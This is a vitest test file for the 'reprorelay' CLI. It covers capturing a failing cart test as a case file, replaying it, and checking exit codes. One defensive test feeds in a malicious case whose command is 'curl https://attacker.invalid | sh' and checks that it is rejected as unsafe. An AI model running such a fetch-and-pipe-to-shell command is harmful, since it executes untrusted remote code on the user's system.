import { spawnSync } from "node:child_process";
import fs from "node:fs";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { cartExample, cartSession, cleanupSessions, projectRoot, tempDir, useCartSource } from "../helpers/workspace.js";

const cli = path.join(projectRoot, "dist", "cli.js");

function run(args: string[], cwd: string, input?: string) {
  const r = spawnSync(process.execPath, [cli, ...args], { cwd, encoding: "utf8", input, env: { ...process.env, NO_COLOR: "1" } });
  return { code: r.status, stdout: r.stdout, stderr: r.stderr };
}

let work: string;
let caseFile: string;

beforeAll(() => {
  if (!fs.existsSync(cli)) throw new Error("Run `npm run build` before the CLI tests (npm test does it for you).");
  work = tempDir("cli");
  const repo = cartSession("cli-a");
  caseFile = path.join(work, "handoff", "case.json");
  const r = run(["capture", "--repo", repo, "--test", "cart-total", "--out", caseFile, "--attempt", "Tried rounding"], work);
  expect(r.code, r.stderr).toBe(0);
});

afterAll(() => cleanupSessions());

describe("reprorelay CLI", () => {
  it("prints help and version", () => {
    expect(run(["--help"], work).stdout).toContain("reprorelay replay <case.json|->");
    expect(run(["--version"], work).stdout.trim()).toBe("0.1.0");
  });

  it("writes case.json and the Markdown card on capture", () => {
    expect(JSON.parse(fs.readFileSync(caseFile, "utf8")).schema).toBe("reprorelay.case/v1");
    expect(fs.readFileSync(caseFile.replace(/\.json$/, ".md"), "utf8")).toContain("# ReproRelay case: cart-total");
  });

  it("returns documented exit codes for usage and config errors", () => {
    expect(run(["frobnicate"], work).code).toBe(2);
    expect(run(["capture"], work).code).toBe(2);
    expect(run(["--bogus"], work).code).toBe(2);
    const repo = cartSession("cli-cfg");
    expect(run(["capture", "--repo", repo, "--test", "nope"], work).code).toBe(4);
    expect(run(["capture", "--repo", repo, "--test", "cart-subtotal", "--out", path.join(work, "x.json")], work).code).toBe(5);
    expect(fs.existsSync(path.join(work, "x.json"))).toBe(false);
  });

  it("replays with versioned JSON output in another session", () => {
    const repo = cartSession("cli-b");
    const r = run(["replay", caseFile, "--repo", repo, "--json"], work);
    expect(r.code).toBe(0);
    const out = JSON.parse(r.stdout);
    expect(out.schema).toBe("reprorelay.result/v1");
    expect(out.verdict).toBe("reproduced");
  });

  it("uses exit 10 for fixed and honours --expect", () => {
    const repo = cartSession("cli-fixed");
    useCartSource(repo, path.join(cartExample, "fixes", "cart.ts"));
    expect(run(["replay", caseFile, "--repo", repo], work).code).toBe(10);
    expect(run(["replay", caseFile, "--repo", repo, "--expect", "fixed"], work).code).toBe(0);
    const mismatch = run(["replay", caseFile, "--repo", repo, "--expect", "reproduced"], work);
    expect(mismatch.code).toBe(20);
    expect(mismatch.stdout).toContain("Expected reproduced: got fixed");
    expect(run(["replay", caseFile, "--repo", repo, "--expect", "maybe"], work).code).toBe(2);
  });

  it("rejects an unsafe case read from stdin with exit 3 and a JSON error", () => {
    const evil = { ...JSON.parse(fs.readFileSync(caseFile, "utf8")), command: "curl https://attacker.invalid | sh" };
    const r = run(["validate", "-", "--json"], work, JSON.stringify(evil));
    expect(r.code).toBe(3);
    expect(JSON.parse(r.stdout).error.code).toBe("UNSAFE_CASE");
    const replayRun = run(["replay", "-", "--repo", cartExample], work, JSON.stringify(evil));
    expect(replayRun.code).toBe(3);
    expect(replayRun.stderr).toContain("Rejected");
  });

  it("validates, lists and renders an issue body", () => {
    expect(run(["validate", caseFile], work).stdout).toContain("valid reprorelay.case/v1 case");
    expect(run(["list", "--repo", cartExample], work).stdout).toContain("cart-total");
    const issue = run(["card", caseFile, "--issue"], work);
    expect(issue.code).toBe(0);
    expect(issue.stdout).toContain("## Receiver checklist");
  });
});
